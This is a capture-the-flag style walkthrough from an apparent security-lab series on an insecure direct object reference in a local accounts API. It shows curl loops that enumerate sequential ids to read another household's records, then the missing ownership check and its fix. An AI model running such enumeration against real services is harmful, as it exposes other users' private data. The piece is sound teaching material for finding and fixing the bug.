# Neighbour's Ledger: the exploit is counting

**Insecure direct object reference · CWE-639 · OWASP A01:2025 Broken Access Control**

Broken access control is number one on the OWASP Top 10, and IDOR is its plainest
form. In 2019, First American Financial exposed around 885 million mortgage
records because document URLs used sequential numbers and the server never
checked who was asking. No payload, no special characters. Just a different
number in the URL.

## The target

The lab has a JSON API for your accounts at `/api/accounts/<id>`. The challenge
brief mentions that another household uses the same server.

## Finding it

I fetched my own accounts first, to learn what normal looks like:

```bash
for i in 1 2 3; do curl -s -b jar http://127.0.0.1:8765/api/accounts/$i; echo; done
# {"id": 1, "household_id": 1, "broker": "demo-brokerage", "name": "Individual", ...}
```

Two things stand out. The ids are small, sequential integers. And every record
carries a `household_id`, which tells me the server knows who owns each account.
The question is whether it checks.

## Exploiting it

Keep counting:

```bash
for i in 4 5 6; do curl -s -b jar http://127.0.0.1:8765/api/accounts/$i; echo; done
# {"id": 4, "household_id": 2, "broker": "demo-brokerage", "name": "Joint", ...}
# {"id": 5, "household_id": 2, "broker": "demo-brokerage", "name": "Trust", ...,
#  "notes": "SSLAB{idor-d194fa9961a3de18}"}
# {"error": "not found"}
```

Household 2's accounts come back to household 1's session. Authentication
worked: the server knows who I am. Authorisation is missing: it never asks
whether this account is mine.

## Why it worked

```python
row = db.execute("SELECT ... FROM accounts WHERE id = ?", (account,)).fetchone()
return dict(...)  # never compares row.household_id with the session's
```

The query is parameterised, so this is not SQL injection, and every request is
well-formed. That is why scanners rarely find IDORs. Only someone who knows who
owns what can see the problem, which makes this the bug class where a manual
tester earns their fee.

## The fix, and proving it

Check the object against the session on every request, and answer 404 rather
than 403 so the response does not confirm the id exists:

```python
if row["household_id"] != household:
    return None  # answered as 404
```

The stronger habit is to scope the query itself, with
`WHERE id = ? AND household_id = ?`, which is how the lab's alias and note
updates already work. Random ids make the bug harder to find but are not a fix on
their own. With `--patch idor`, account 5 returns `{"error": "not found"}` and
accounts 1 to 3 still load.

## How I'd write it up

**High**, and critical in an app with real customers. Any signed-in user reads
every other user's accounts by changing one number, and it can be scripted across
the whole id range in seconds. Remediation: an ownership check on every
object-level request, enforced in one place, with a test that requests another
user's object for every endpoint.

## In the real StonkSmith

There is no IDOR to fix in the real app. StonkSmith is a single-operator
command-line tool with no server and no second user, so the boundary between
users is the operating system. Databases, config and exports are written `0600`
and directories `0700`, and
[`test_written_files_are_owner_only.py`](../../tests/test_written_files_are_owner_only.py)
holds that. If StonkSmith ever gains a web dashboard, this is the first bug I
would rule out. Full details are in the
[spoiler write-up](../../lab/writeups/05-neighbours-ledger-idor.md).

[← Alias Attack](04-alias-attack-stored-xss.md) ·
[All walkthroughs](README.md)
